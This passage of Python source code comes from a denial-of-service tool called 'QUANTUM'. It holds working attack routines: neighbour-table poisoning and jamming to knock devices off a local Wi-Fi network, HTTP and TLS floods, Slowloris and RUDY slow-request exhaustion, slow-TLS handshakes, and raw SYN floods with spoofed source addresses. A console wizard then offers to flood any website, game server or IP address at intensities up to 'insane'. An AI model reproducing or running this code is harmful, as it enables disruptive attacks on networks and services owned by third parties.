                      ICMPv6ND_RA(routerlifetime=1800),
                      iface=iface, count=5, verbose=0)
            except Exception:
                pass

    def _name_one(self, ip):
        try:
            nm = socket.gethostbyaddr(ip)[0]
            with self.lock:
                self._victim_names[ip] = nm
        except Exception:
            pass

    def _kick_names(self):
        with self.lock:
            todo = [ip for ip, _ in self._victims
                    if ip not in self._victim_names][:24]
            for ip in todo:
                self._victim_names[ip] = ""
        for ip in todo:
            threading.Thread(target=self._name_one, args=(ip,), daemon=True,
                             name="qa-name").start()

    def _run_wifi(self):
        net = self._net
        ddos = self.attack == "ddos"
        v6 = self.family == "ipv6"
        ev = self.stop_ev
        try:
            self._set(1, "connected devices — sweeping segment")
            self._victims = self._scan_victims()
            self._kick_names()
            self.stats["victims"] = len(self._victims)
            self.stats["devices"] = len(self._victims) + 2
            self._log("segment sweep: %d hosts found" % len(self._victims))
            if ev.wait(0.9):
                return

            self._set(2, "disconnect all — poisoning neighbour tables")
            if not self._victims:
                self._victims = self._scan_victims()
                self._kick_names()
                self.stats["victims"] = len(self._victims)
                self.stats["devices"] = len(self._victims) + 2
            self._poison_thread = threading.Thread(target=self._poison_loop,
                                                   daemon=True, name="qa-poison")
            self._poison_thread.start()
            self._log("address resolution hijacked")
            if ev.wait(1.2):
                return

            self._set(3, "jam wifi — saturating airtime")
            try:
                self._jam(ddos)
            except Exception as ex:
                log("jam err %r" % (ex,))
            self._log("channel saturated")
            if ev.wait(1.2):
                return

            self._set(4, ("DDoS" if ddos else "DoS") + " active — flood engaged")
            if ddos:
                self._spawn_floods(net["gw"], net)
            self._log("pressure sustained")

            tick = 0
            while not ev.is_set():
                try:
                    self._jam(ddos)
                except Exception as ex:
                    log("jam err %r" % (ex,))
                tick += 1
                if tick % 10 == 0:
                    more = self._scan_victims()
                    seen = {ip for ip, _ in self._victims}
                    for ip, mac in more:
                        if ip not in seen:
                            self._victims.append((ip, mac))
                            seen.add(ip)
                    self._kick_names()
                    self.stats["victims"] = len(self._victims)
                    self.stats["devices"] = len(self._victims) + 2
                ev.wait(0.8 if ddos else 1.2)
        finally:
            ev.set()
            pt = self._poison_thread
            if pt is not None and pt.is_alive():
                pt.join(timeout=2.0)
            for t in self._floods:
                try:
                    t.join(timeout=1.0)
                except Exception:
                    pass
            self._restore_wifi(True)
            self._log("restore frames sent")

    # ------------------------------------------------------------- website ops
    def _flush_web_stats(self, req_delta, conn_delta):
        with self.lock:
            self.stats["requests"] += req_delta
            self.stats["conns"] = max(0, self.stats["conns"] + conn_delta)

    def _web_flood_worker(self, fam, ip, ports, host, max_socks, pipe=2):
        """Non-blocking HTTP/1.1 flood pool: connect → send pipelined requests →
        drain → recycle. Randomised headers, paths, methods, keep-alive."""
        ev = self.stop_ev
        pool = {}
        req_local = 0
        conn_local = 0
        flush_t = time.time()

        def drop(s):
            try:
                s.close()
            except Exception:
                pass
            pool.pop(s, None)

        def build(port, left):
            k = max(1, min(pipe, left))
            buf = b"".join(_http_request(host, port, keepalive=(left - i) > 1)
                           for i in range(k))
            return buf, k

        while not ev.is_set():
            now = time.time()

            guard = 0
            while len(pool) < max_socks and guard < max_socks and not ev.is_set():
                guard += 1
                p = random.choice(ports)
                s = None
                try:
                    s = self._sock(fam, socket.SOCK_STREAM)
                    s.setblocking(False)
                    try:
                        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                    except Exception:
                        pass
                    addr = (ip, p) if fam == socket.AF_INET else (ip, p, 0, 0)
                    err = s.connect_ex(addr)
                    if err == 0:
                        pool[s] = {"st": "s", "port": p, "buf": b"", "sent": 0,
                                   "left": random.randint(4, 24), "born": now,
                                   "k": 0}
                        d = pool[s]
                        d["buf"], d["k"] = build(p, d["left"])
                    elif err in _INPROGRESS:
                        pool[s] = {"st": "c", "port": p, "buf": b"", "sent": 0,
                                   "left": random.randint(4, 24), "born": now,
                                   "k": 0}
                    else:
                        s.close()
                except Exception:
                    if s is not None:
                        try:
                            s.close()
                        except Exception:
                            pass

            if not pool:
                if time.time() - flush_t >= 0.2:
                    self._flush_web_stats(req_local, -conn_local)
                    req_local = 0
                    conn_local = 0
                    flush_t = time.time()
                ev.wait(0.004)
                continue

            for s in list(pool):
                if now - pool[s]["born"] > 12.0:
                    drop(s)

            wl = [s for s, d in pool.items() if d["st"] in ("c", "s")]
            rl = list(pool.keys())
            try:
                r, w, x = select.select(rl, wl, list(pool.keys()), 0.004)
            except Exception:
                for s in list(pool):
                    try:
                        if s.fileno() < 0:
                            drop(s)
                    except Exception:
                        drop(s)
                continue

            for s in x:
                drop(s)

            for s in w:
                d = pool.get(s)
                if not d:
                    continue
                if d["st"] == "c":
                    try:
                        err = s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
                    except Exception:
                        err = 1
                    if err != 0:
                        drop(s)
                        continue
                    d["st"] = "s"
                    d["buf"], d["k"] = build(d["port"], d["left"])
                    d["sent"] = 0
                if d["st"] == "s":
                    try:
                        n = s.send(d["buf"][d["sent"]:])
                    except (BlockingIOError, InterruptedError):
                        continue
                    except Exception:
                        drop(s)
                        continue
                    if n <= 0:
                        drop(s)
                        continue
                    d["sent"] += n
                    if d["sent"] >= len(d["buf"]):
                        req_local += d["k"]
                        d["left"] -= d["k"]
                        if d["left"] > 0:
                            d["buf"], d["k"] = build(d["port"], d["left"])
                            d["sent"] = 0
                        else:
                            drop(s)

            for s in r:
                d = pool.get(s)
                if not d or s not in pool:
                    continue
                try:
                    data = s.recv(65536)
                except (BlockingIOError, InterruptedError):
                    continue
                except Exception:
                    drop(s)
                    continue
                if not data:
                    drop(s)

            if time.time() - flush_t >= 0.12:
                self._flush_web_stats(req_local, len(pool) - conn_local)
                req_local = 0
                conn_local = len(pool)
                flush_t = time.time()

        self._flush_web_stats(req_local, -conn_local)

    def _tls_flood_worker(self, fam, ip, port, host, max_socks):
        """Aborted TLS handshake flood — real ClientHello with SNI, socket cut
        right after the hello lands so the server pays handshake cost."""
        ev = self.stop_ev
        pool = {}
        req_local = 0
        flush_t = time.time()
        while not ev.is_set():
            now = time.time()
            guard = 0
            while len(pool) < max_socks and guard < max_socks and not ev.is_set():
                guard += 1
                s = None
                try:
                    s = self._sock(fam, socket.SOCK_STREAM)
                    s.setblocking(False)
                    addr = (ip, port) if fam == socket.AF_INET else (ip, port, 0, 0)
                    err = s.connect_ex(addr)
                    if err in _INPROGRESS:
                        pool[s] = {"born": now, "hello": _tls_client_hello(host)}
                    elif err == 0:
                        try:
                            s.send(_tls_client_hello(host))
                            req_local += 1
                        except Exception:
                            pass
                        s.close()
                    else:
                        s.close()
                except Exception:
                    if s is not None:
                        try:
                            s.close()
                        except Exception:
                            pass
            if not pool:
                ev.wait(0.004)
                continue
            for s in list(pool):
                if now - pool[s]["born"] > 5.0:
                    try:
                        s.close()
                    except Exception:
                        pass
                    pool.pop(s, None)
            try:
                _, w, x = select.select([], list(pool.keys()), list(pool.keys()), 0.004)
            except Exception:
                pool.clear()
                continue
            for s in list(x) + list(w):
                d = pool.pop(s, None)
                if not d:
                    continue
                try:
                    err = s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
                    if err == 0:
                        try:
                            s.send(d["hello"])
                            req_local += 1
                        except Exception:
                            pass
                except Exception:
                    pass
                try:
                    s.close()
                except Exception:
                    pass
            if time.time() - flush_t >= 0.15:
                self._flush_web_stats(req_local, 0)
                req_local = 0
                flush_t = time.time()
        self._flush_web_stats(req_local, 0)

    def _slow_worker(self, fam, ip, ports, host, target_socks):
        """Slowloris connection exhaustion: open sockets, send partial headers,
        drip one header line every few seconds and hold them open."""
        ev = self.stop_ev
        held = []
        ua = random.choice(_UA_POOL)
        while not ev.is_set():
            while len(held) < target_socks and not ev.is_set():
                p = random.choice(ports)
                s = None
                try:
                    s = self._sock(fam, socket.SOCK_STREAM)
                    s.settimeout(1.4)
                    addr = (ip, p) if fam == socket.AF_INET else (ip, p, 0, 0)
                    s.connect(addr)
                    head = ("GET /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                            "Accept: text/html,*/*\r\n" % (_rtok(10), host, ua)).encode()
                    s.sendall(head)
                    held.append([s, time.time()])
                except Exception:
                    if s is not None:
                        try:
                            s.close()
                        except Exception:
                            pass
                    break
            now = time.time()
            for item in list(held):
                if now - item[1] >= 3.5:
                    try:
                        item[0].sendall(("X-%s: %s\r\n" % (_rtok(6), _rtok(14))).encode())
                        item[1] = now
                    except Exception:
                        try:
                            item[0].close()
                        except Exception:
                            pass
                        held.remove(item)
            ev.wait(0.35)
        for item in held:
            try:
                item[0].close()
            except Exception:
                pass

    def _rudy_worker(self, fam, ip, ports, host, target_socks):
        """RUDY slow-POST exhaustion: advertise a huge Content-Length, drip a
        single byte of the body every few seconds, keep the request half-served."""
        ev = self.stop_ev
        held = []
        while not ev.is_set():
            while len(held) < target_socks and not ev.is_set():
                p = random.choice(ports)
                s = None
                try:
                    s = self._sock(fam, socket.SOCK_STREAM)
                    s.settimeout(1.4)
                    addr = (ip, p) if fam == socket.AF_INET else (ip, p, 0, 0)
                    s.connect(addr)
                    clen = random.randint(500000, 2000000)
                    head = ("POST /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n"
                            "Content-Type: application/x-www-form-urlencoded\r\n"
                            "Content-Length: %d\r\nConnection: keep-alive\r\n\r\n"
                            % (_rtok(9), host, random.choice(_UA_POOL), clen)).encode()
                    s.sendall(head + b"a")
                    held.append([s, time.time()])
                except Exception:
                    if s is not None:
                        try:
                            s.close()
                        except Exception:
                            pass
                    break
            now = time.time()
            for item in list(held):
                if now - item[1] >= 2.4:
                    try:
                        item[0].sendall(b"x")
                        item[1] = now
                    except Exception:
                        try:
                            item[0].close()
                        except Exception:
                            pass
                        held.remove(item)
            ev.wait(0.5)
        for item in held:
            try:
                item[0].close()
            except Exception:
                pass

    def _tls_real_worker(self, fam, ip, port, host):
        """Real TLS session: full handshake (SNI + ALPN) then pipelined
        randomised HTTP/1.1 requests over the encrypted channel."""
        ev = self.stop_ev
        ctx = _ssl_ctx()
        while not ev.is_set():
            raw = None
            tls = None
            counted = False
            try:
                raw = self._sock(fam, socket.SOCK_STREAM)
                raw.settimeout(2.5)
                try:
                    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except Exception:
                    pass
                addr = (ip, port) if fam == socket.AF_INET else (ip, port, 0, 0)
                raw.connect(addr)
                try:
                    tls = ctx.wrap_socket(raw, server_hostname=host)
                except Exception:
                    try:
                        tls = ctx.wrap_socket(raw)
                    except Exception:
                        raise
                tls.settimeout(1.2)
                counted = True
                self._flush_web_stats(0, 1)
                pipe = random.randint(2, 5)
                for _ in range(random.randint(3, 14)):
                    if ev.is_set():
                        break
                    payload = b"".join(_http_request(host, port, keepalive=True)
                                       for _ in range(pipe))
                    tls.sendall(payload)
                    self._flush_web_stats(pipe, 0)
                    try:
                        tls.recv(65536)
                    except socket.timeout:
                        pass
                    except Exception:
                        break
            except Exception:
                pass
            finally:
                for s in (tls, raw):
                    if s is not None:
                        try:
                            s.close()
                        except Exception:
                            pass
                if counted:
                    self._flush_web_stats(0, -1)
            ev.wait(random.uniform(0.005, 0.04))

    def _tls_slow_worker(self, fam, ip, port, host, target_socks):
        """Slow-TLS handshake exhaustion: connect, send only the first bytes
        of a ClientHello record, trickle one byte every few seconds and hold."""
        ev = self.stop_ev
        held = []
        hello = _tls_client_hello(host)
        while not ev.is_set():
            while len(held) < target_socks and not ev.is_set():
                s = None
                try:
                    s = self._sock(fam, socket.SOCK_STREAM)
                    s.settimeout(1.4)
                    addr = (ip, port) if fam == socket.AF_INET else (ip, port, 0, 0)
                    s.connect(addr)
                    cut = random.randint(5, 12)
                    s.sendall(hello[:cut])
                    held.append([s, time.time(), cut, hello, 0])
                except Exception:
                    if s is not None:
                        try:
                            s.close()
                        except Exception:
                            pass
                    break
            now = time.time()
            for item in list(held):
                s, t0, cut, hel, pos = item
                if now - t0 > 18.0:
                    try:
                        s.close()
                    except Exception:
                        pass
                    held.remove(item)
                    continue
                if now - item[1] >= 2.8:
                    nxt = cut + 1 + (pos % 3)
                    try:
                        s.sendall(hel[cut:nxt])
                        item[2] = nxt
                        item[1] = now
                        item[4] = pos + 1
                        if nxt >= len(hel):
                            item[2] = random.randint(5, 12)
                            item[4] = 0
                    except Exception:
                        try:
                            s.close()
                        except Exception:
                            pass
                        held.remove(item)
            ev.wait(0.5)
        for item in held:
            try:
                item[0].close()
            except Exception:
                pass

    def _syn_worker(self, ip, ports, iface, hopmac, batch):
        """Raw TCP SYN flood with randomised source IPs (IPv4, via Npcap sendp)."""
        ev = self.stop_ev
        while not ev.is_set():
            pkts = []
            for _ in range(batch):
                sport = random.randint(1024, 65535)
                p = random.choice(ports)
                src = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                                       random.randint(0, 255), random.randint(1, 254))
                pkts.append(Ether(dst=hopmac) /
                            IP(src=src, dst=ip, ttl=random.randint(48, 128)) /
                            TCP(sport=sport, dport=p, flags="S",
                                seq=random.getrandbits(32)))
            try:
                sendp(pkts, iface=iface, verbose=0)
            except Exception as ex:
                log("syn err %r" % (ex,))
                self._log("raw syn unavailable: %s" % str(ex)[:60])
                return
            with self.lock:
                self.stats["packets"] += batch
            ev.wait(0.002)

    def _run_website(self):
        ip = str(ipaddress.ip_address(self.target))
        fam = socket.AF_INET if self.family == "ipv4" else socket.AF_INET6
        ddos = self.attack == "ddos"
        ev = self.stop_ev
        host = self.host or ip
        sc = SCALE[self.intensity]

        self._set(1, "connected — resolving target")
        if self.port:
            probe = [self.port]
        elif self.kind == "other":
            probe = list(_OTHER_PORTS)
        else:
            probe = [80, 443]
        alive = []

        def probe_one(p):
            s = None
            try:
                s = self._sock(fam, socket.SOCK_STREAM)
                s.settimeout(1.2)
                addr = (ip, p) if fam == socket.AF_INET else (ip, p, 0, 0)
                s.connect(addr)
                alive.append(p)
            except Exception:
                pass
            finally:
                if s is not None:
                    try:
                        s.close()
                    except Exception:
                        pass

        pts = [threading.Thread(target=probe_one, args=(p,), daemon=True) for p in probe]
        for t in pts:
            t.start()
        for t in pts:
            t.join(timeout=1.6)
        self._log("reachable ports: %s" % (",".join(map(str, sorted(alive))) or "none"))
        if ev.wait(0.9):
            return

        self._set(2, "service ports enumerated")
        iface = hopmac = None
        if self.family == "ipv4":
            try:
                iface, hop = self._l2_route(ip)
                hopmac = _gw_mac(iface, hop)
            except Exception:
                hopmac = None
        if ev.wait(0.8):
            return

        self._set(3, "opening connections")
        if ev.wait(0.8):
            return

        self._set(4, ("DDoS" if ddos else "DoS") + " active — multi-vector flood")
        ports = sorted(alive) or probe
        raw_ports = (sorted(set(_OTHER_PORTS) | set(alive))
                     if self.kind == "other" else ports)
        plain_ports, tls_ports = _split_ports(ports)
        web_threads = max(1, sc["web"]) if ddos else 1
        conns = sc["conns"] if ddos else 3
        slow_n = sc["slow"] if ddos else 4
        rudy_n = sc["rudy"] if ddos else 3
        tls_threads = max(1, sc["tls"]) if ddos else 1
        tlsreq_threads = max(1, sc["tlsreq"]) if ddos else 1
        tls_conns = max(6, conns if ddos else 4)

        def spawn(fn, args, name):
            t = threading.Thread(target=fn, args=args, daemon=True, name=name)
            t.start()
            self._floods.append(t)

        # ── plaintext HTTP vectors (ports that actually speak HTTP)
        if plain_ports:
            for i in range(web_threads):
                spawn(self._web_flood_worker,
                      (fam, ip, plain_ports, host, conns, sc["pipe"] if ddos else 1),
                      "qa-web%d" % i)
            spawn(self._slow_worker, (fam, ip, plain_ports, host, slow_n), "qa-slow")
            spawn(self._rudy_worker, (fam, ip, plain_ports, host, rudy_n), "qa-rudy")

        # ── TLS vectors (real encrypted requests + handshake exhaustion)
        if tls_ports:
            for i in range(tlsreq_threads):
                spawn(self._tls_real_worker, (fam, ip, random.choice(tls_ports), host),
                      "qa-tlsreq%d" % i)
            for i in range(tls_threads):
                spawn(self._tls_flood_worker,
                      (fam, ip, random.choice(tls_ports), host, max(8, tls_conns // 2)),
                      "qa-tls%d" % i)
            spawn(self._tls_slow_worker,
                  (fam, ip, random.choice(tls_ports), host, slow_n), "qa-tlsslow")

        # ── raw SYN flood (IPv4, Npcap) — also used by "other" in DoS mode
        syn_on = False
        raw_on = False
        raw_ok = self.family == "ipv4" and hopmac and (ddos or self.kind == "other")
        syn_n = raw_n = 0
        if raw_ok:
            batches = {"low": 8, "medium": 18, "high": 34, "insane": 60}
            syn_n = sc["syn"] if ddos else 1
            raw_n = max(1, sc.get("raw", 2)) if ddos else 1
            for i in range(syn_n):
                spawn(self._syn_worker,
                      (ip, raw_ports, iface, hopmac, batches[self.intensity]),
                      "qa-syn%d" % i)
            syn_on = True
            for i in range(raw_n):
                spawn(self._raw_udp_worker, (ip, iface, hopmac, batches[self.intensity], raw_ports),
                      "qa-rawudp%d" % i)
            raw_on = True

        parts = []
        if plain_ports:
            parts.append("http x%d/%dconns · pipeline %d · slowloris %d · rudy %d" % (
                web_threads, conns * web_threads,
                sc["pipe"] if ddos else 1, slow_n, rudy_n))
        if tls_ports:
            parts.append("tls-req x%d · tls-hello x%d/%d · tls-slow %d" % (
                tlsreq_threads, tls_threads, tls_conns * tls_threads, slow_n))
        parts.append("syn %s" % ("x%d" % syn_n if syn_on else "off"))
        if raw_on:
            parts.append("raw-udp x%d" % raw_n)
        self._log("ports http:%s tls:%s" % (
            ",".join(map(str, plain_ports)) or "-",
            ",".join(map(str, tls_ports)) or "-"))
        self._log("vectors: " + " · ".join(parts))
        self._log("pressure sustained")

        while not ev.is_set():
            ev.wait(0.3)
        for t in self._floods:
            try:
                t.join(timeout=1.6)
            except Exception:
                pass
        self._flush_web_stats(0, 0)
        with self.lock:
            self.stats["conns"] = 0
        self._log("connections closed")


ENG = Engine()


# ═════════════════════════════════════════════════════════════════════════════
#  CONSOLE UI
# ═════════════════════════════════════════════════════════════════════════════
R = "\x1b[38;2;255;45;45m"
Y = "\x1b[38;2;255;196;0m"
GREEN = "\x1b[38;2;70;255;130m"
W = "\x1b[38;2;240;240;238m"
DIM = "\x1b[38;2;120;120;132m"
B = "\x1b[1m"
REV_Y = "\x1b[48;2;255;196;0m\x1b[38;2;10;10;11m"
REV_R = "\x1b[48;2;255;45;45m\x1b[38;2;10;10;11m"
RST = "\x1b[0m"
ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")


def vlen(s):
    return len(ANSI_RE.sub("", s))


def lpadc(s, width):
    return s + " " * max(0, width - vlen(s))


def center(s, width):
    return " " * max(0, (width - vlen(s)) // 2) + s


GLYPH = {
    "Q": ["  ___  ", " / _ \\ ", "| | | |", "| |_| |", " \\__\\_\\"],
    "U": [" _   _ ", "| | | |", "| | | |", "| |_| |", " \\___/ "],
    "A": ["    _    ", "   / \\   ", "  / _ \\  ", " / ___ \\ ", "/_/   \\_\\"],
    "N": [" _   _ ", "| \\ | |", "|  \\| |", "| |\\  |", "|_| \\_|"],
    "T": [" _____ ", "|_   _|", "  | |  ", "  | |  ", "  |_|  "],
    "M": [" __  __ ", "|  \\/  |", "| |\\/| |", "| |  | |", "|_|  |_|"],
}


def make_banner(word="QUANTUM"):
    rows = [""] * 5
    for ch in word:
        g = GLYPH[ch]
        for i in range(5):
            rows[i] += g[i] + " "
    return [r.rstrip() for r in rows]


# ── big ANSI-shadow logo for the main screen ────────────────────────────────
_BIG = {
    "Q": [" ██████╗ ",
          "██╔═══██╗",
          "██║   ██║",
          "██║▄▄ ██║",
          "╚██████╔╝",
          " ╚══▀▀═╝ "],
    "U": ["██╗   ██╗",
          "██║   ██║",
          "██║   ██║",
          "██║   ██║",
          "╚██████╔╝",
          " ╚═════╝ "],
    "A": [" █████╗ ",
          "██╔══██╗",
          "███████║",
          "██╔══██║",
          "██║  ██║",
          "╚═╝  ╚═╝"],
    "N": ["███╗   ██╗",
          "████╗  ██║",
          "██╔██╗ ██║",
          "██║╚██╗██║",
          "██║ ╚████║",
          "╚═╝  ╚═══╝"],
    "T": ["████████╗",
          "╚══██╔══╝",
          "   ██║   ",
          "   ██║   ",
          "   ██║   ",
          "   ╚═╝   "],
    "M": ["███╗   ███╗",
          "████╗ ████║",
          "██╔████╔██║",
          "██║╚██╔╝██║",
          "██║ ╚═╝ ██║",
          "╚═╝     ╚═╝"],
}


def make_logo():
    rows = [""] * 6
    for ch in "QUANTUM":
        g = _BIG[ch]
        for i in range(6):
            rows[i] += g[i] + " "
    return [r.rstrip() for r in rows]


LOGO_WIDTH = len(make_logo()[0])


def opt_desc():
    return {
        "kind": {
            "wifi": "attack the local network — disconnect every device on the segment",
            "website": "flood a remote host or link — full multi-vector pressure",
            "other": "any IP — game server, VPS, server, device: full flood on every port",
        },
        "attack": {
            "ddos": "full multi-vector flood — every worker, pool and burst scaled",
            "dos": "single-stream lightweight flood",
        },
        "family": {
            "ipv4": "IPv4 target / gateway",
            "ipv6": "IPv6 target / gateway",
        },
        "intensity": {
            "low": "light — a few workers, low volume",
            "medium": "balanced — default pressure",
            "high": "heavy — wider pools, deeper bursts",
            "insane": "maximum — every vector at full scale",
        },
        "duration": {
            "0": "no timer — runs until you stop it",
            "30": "auto-stops after 30 seconds · restores network",
            "60": "auto-stops after 1 minute · restores network",
            "120": "auto-stops after 2 minutes · restores network",
            "300": "auto-stops after 5 minutes · restores network",
        },
        "port": {
            "0": "probe both 80 and 443 automatically",
            "80": "plaintext HTTP only",
            "443": "TLS 443 — full encrypted vectors",
            "8080": "alternate HTTP port",
            "8443": "alternate TLS port",
        },
        "addr_type": {
            "ip": "type an IP address or hostname — DNS resolved automatically",
            "link": "paste any URL — its host is extracted and resolved to an IP",
        },
    }


STEP_TITLES = {
    "kind": "CHOOSE TARGET",
    "attack": "CHOOSE MODE",
    "family": "CHOOSE PROTOCOL",
    "intensity": "CHOOSE INTENSITY",
    "duration": "CHOOSE DURATION",
    "port": "CHOOSE PORT",
    "addr_type": "CHOOSE ADDRESS TYPE",
    "address": "ENTER TARGET",
    "scan": "LOCAL SCAN",
    "start": "CONFIRM & LAUNCH",
}


OPTS = {
    "kind":      [("wifi", "Wi-Fi"), ("website", "Website"), ("other", "Other (Any IP)")],
    "attack":    [("ddos", "DDoS"), ("dos", "DoS")],
    "family":    [("ipv4", "IPv4"), ("ipv6", "IPv6")],
    "intensity": [("low", "Low"), ("medium", "Medium"), ("high", "High"), ("insane", "Insane")],
    "duration":  [("0", "Unlimited"), ("30", "30 sec"), ("60", "60 sec"),
                  ("120", "2 min"), ("300", "5 min")],
    "port":      [("0", "Auto 80 / 443"), ("80", "HTTP 80"), ("443", "HTTPS 443"),
                  ("8080", "8080"), ("8443", "8443")],
    "addr_type": [("ip", "IP Address"), ("link", "Link")],
}
LABELS = {
    "kind": "TARGET", "attack": "MODE", "family": "PROTOCOL",
    "intensity": "INTENSITY", "duration": "DURATION", "port": "PORT",
    "addr_type": "ADDRESS",
}
KIND_NAME = {"wifi": "WIFI", "website": "WEBSITE", "other": "ANY IP"}
ATK_NAME = {"ddos": "DDoS", "dos": "DoS"}
FAM_NAME = {"ipv4": "IPv4", "ipv6": "IPv6"}
INT_NAME = {"low": "LOW", "medium": "MEDIUM", "high": "HIGH", "insane": "INSANE"}

STAGES_WIFI = ["CONNECTED DEVICES", "DISCONNECT ALL", "JAM WI-FI", None]
STAGES_WEB = ["CONNECTED", "ENUMERATE PORTS", "OPEN CONNECTIONS", None]
STAGES_OTHER = ["TARGET LOCK", "ENUMERATE ALL PORTS", "OPEN CONNECTIONS", None]
SCAN_PHASES_WIFI = ["ENUMERATING VISIBLE SSIDS", "PROBING HIDDEN FRAMES",
                    "READING BSSID / BAND / CHANNEL", "MERGING RADIO BANDS"]
SCAN_PHASES_WEB = ["SWEEPING NEIGHBOUR TABLE", "RESOLVING NAMES & VENDORS",
                   "PROBING COMMON PORTS", "SSDP / IPV6 NEIGHBOURS"]
SPARK = "▁▂▃▄▅▆▇█"

INDENT = 15
FIELD_W = 26


def enable_vt():
    if not IS_WIN:
        _posix_tty()
        return
    try:
        k = ctypes.windll.kernel32
        h = k.GetStdHandle(-11)
        m = ctypes.c_uint32()
        if k.GetConsoleMode(h, ctypes.byref(m)):
            k.SetConsoleMode(h, m.value | 0x0004)
        hi = k.GetStdHandle(-10)
        mi = ctypes.c_uint32()
        if k.GetConsoleMode(hi, ctypes.byref(mi)):
            k.SetConsoleMode(hi, mi.value & ~0x0001)
    except Exception:
        pass


if os.name == "nt":
    import msvcrt

    def wait_key(ms):
        deadline = time.time() + ms / 1000.0
        while True:
            if msvcrt.kbhit():
                ch = msvcrt.getwch()
                if ch in ("\x00", "\xe0"):
                    code = msvcrt.getwch()
                    return {"H": "up", "P": "down", "K": "left", "M": "right"}.get(code, "none")
                if ch in ("\r", "\n"):
                    return "enter"
                if ch in ("\x08", "\x7f"):
                    return "backspace"
                if ch == "\x1b":
                    return "esc"
                if ch == "\t":
                    return "tab"
                if ch == "\x03":
                    return "ctrlc"
                if ch.isprintable():
                    return ("char", ch)
                return "none"
            if time.time() >= deadline:
                return None
            time.sleep(0.008)
else:
    import tty
    import termios
    import select as _select

    _tty_old = None

    def _posix_tty():
        global _tty_old
        try:
            fd = sys.stdin.fileno()
            if not os.isatty(fd):
                return
            _tty_old = termios.tcgetattr(fd)
            tty.setraw(fd)
        except Exception:
            _tty_old = None

    def _posix_tty_restore():
        global _tty_old
        try:
            if _tty_old is not None:
                termios.tcsetattr(sys.stdin.fileno(), termios.TCSADRAIN, _tty_old)
                _tty_old = None
        except Exception:
            pass

    def wait_key(ms):
        try:
            fd = sys.stdin.fileno()
        except Exception:
            time.sleep(ms / 1000.0)
            return None
        try:
            r, _, _ = _select.select([fd], [], [], ms / 1000.0)
        except Exception:
            time.sleep(ms / 1000.0)
            return None
        if not r:
            return None
        try:
            b = os.read(fd, 1)
        except Exception:
            return None
        if not b:
            return None
        ch = b.decode("utf-8", errors="ignore")
        if ch == "\x1b":
            seq = b""
            try:
                if _select.select([fd], [], [], 0.02)[0]:
                    seq = os.read(fd, 2)
            except Exception:
                seq = b""
            if seq[:1] == b"[":
                return {"A": "up", "B": "down", "C": "right",
                        "D": "left"}.get(seq[1:2].decode(errors="ignore"), "none")
            return "esc"
        if ch in ("\r", "\n"):
            return "enter"
        if ch in ("\x08", "\x7f"):
            return "backspace"
        if ch == "\t":
            return "tab"
        if ch == "\x03":
            return "ctrlc"
        if ch.isprintable():
            return ("char", ch)
        return "none"


def _gw_target(family):
    iface, myip, gw = wifi_route() or conf.route.route("8.8.8.8")
    if family == "ipv4":
        return gw
    mac = _gw_mac(iface, gw)
    if not mac:
        raise RuntimeError("gateway unreachable")
    return _ll_from_mac(mac)


class App:
    def __init__(self):
        self.kind = "wifi"
        self.attack = "ddos"
        self.family = "ipv4"
        self.intensity = "medium"
        self.duration = "0"
        self.port = "0"
        self.ip = ""
        self.ip_auto = True
        self.addr_type = "ip"          # website: "ip" | "link"
        self.ip_text = ""              # raw address entry (website ip mode)
        self.link_text = ""            # raw pasted link
        self.link_ip = ""              # ip extracted from the link
        self.link_host = ""            # hostname parsed from the link
        self.ip_host = ""              # hostname typed in IP Address mode
        self.host_used = ""            # host/link shown on the ops screen
        self.sel = None
        self.focus = "kind"

        # live network detection
        self.net = {}
        self.net_state = "idle"       # idle | probing | ready | fail
        self.net_result = None
        self.net_manual = False

        self.dd_open = None
        self.dd_idx = 0

        self.editing = False
        self.edit_buf = ""

        # scan (wifi networks or website hosts)
        self.scan_state = "idle"      # idle | scanning | list | picked
        self.scan_items = []
        self.scan_i = 0
        self.scan_prog = 0.0
        self.scan_phase = ""
        self.scan_done = False
        self.scan_t0 = 0.0
        self.scan_dur = 9.0

        # selection profile / detail view
        self.detail = False
        self.detail_item = None

        # deep device scan (local segment)
        self.dev_state = "idle"       # idle | probing | ready
        self.dev_result = None
        self.devices = []
        self.gw_ip = None
        self.dev_prefix = None
        self.dev_t0 = 0.0

        self.running = False
        self.status = None
        self.last_stage = 0
        self.stage_t0 = time.time()
        self.target_used = ""
        self.ssid_used = ""
        self.pps_hist = []
        self.help = False

        self.message = ""
        self.msg_until = 0.0

        self.banner = make_banner()
        self.logo = make_logo()

    # ── helpers ────────────────────────────────────────────────────────
    def set_message(self, text, secs=2.6):
        self.message = text
        self.msg_until = time.time() + secs

    def ip_ok(self):
        v = self.ip.strip()
        if not v:
            return False
        try:
            ip = ipaddress.ip_address(v)
        except Exception:
            return False
        return ip.version == (4 if self.family == "ipv4" else 6)

    def can_start(self):
        if self.kind == "wifi":
            if self.ip.strip() and not self.ip_ok():
                return False
            return bool(self.sel) or self.ip_ok()
        return self.ip_ok()

    def need_text(self):
        if self.ip.strip() and not self.ip_ok():
            return "that is not a valid " + FAM_NAME[self.family] + " address"
        if self.kind == "wifi" and not self.sel and not self.ip_ok():
            return "pick a network or wait for auto-detect"
        if self.kind == "website" and not self.ip_ok():
            if self.addr_type == "link":
                return "enter a link — its ip is extracted automatically"
            return "enter a target address or hostname"
        if self.kind == "other" and not self.ip_ok():
            return "enter the IP address or hostname to flood (any device)"
        return ""

    def resolve_target(self):
        if self.ip_ok():
            return self.ip.strip()
        if self.kind == "wifi" and self.sel:
            return _gw_target(self.family)
        return None

    def _addr_edit_value(self):
        if self.kind == "website" and self.addr_type == "link":
            return self.link_text
        return self.ip

    def steps(self):
        """The wizard: one question at a time. Each step disappears once
        confirmed and the next one takes its place."""
        if self.kind == "other":
            return ["kind", "attack", "family", "address",
                    "intensity", "duration", "scan", "start"]
        st = ["kind", "attack", "family", "intensity", "duration"]
        if self.kind == "website":
            st += ["port", "addr_type"]
        st += ["address", "scan", "start"]
        return st

    def is_any_ip(self):
        return self.kind in ("website", "other")

    def focus_list(self):
        return self.steps()

    def step_index(self):
        st = self.steps()
